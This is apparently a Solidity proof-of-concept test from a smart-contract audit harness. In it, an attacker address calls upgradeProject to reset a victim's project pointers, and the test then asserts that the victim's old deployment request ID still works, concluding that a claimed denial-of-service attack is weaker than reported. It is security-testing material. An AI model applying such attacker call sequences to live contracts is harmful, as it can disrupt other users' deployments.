// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_579_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);

        // 1. Victim creates project + deployment request (worker = dummy => status Issued)
        vm.prank(victim);
        bytes32 reqId = blueprint.createProjectIDAndDeploymentRequest(
            projectId, "base64Proposal", "serverURL"
        );

        // 2. Attacker resets the project pointers
        vm.prank(attacker);
        blueprint.upgradeProject(projectId);

        // 3. Victim submits the OLD requestID despite the reset pointer
        vm.prank(victim);
        bool ok = blueprint.submitDeploymentRequest(projectId, reqId);

        // 4. Old requestID remains usable => reset-based DoS is weaker than claimed
        assertTrue(ok, "old requestID should still be usable after upgradeProject reset");
    }
}
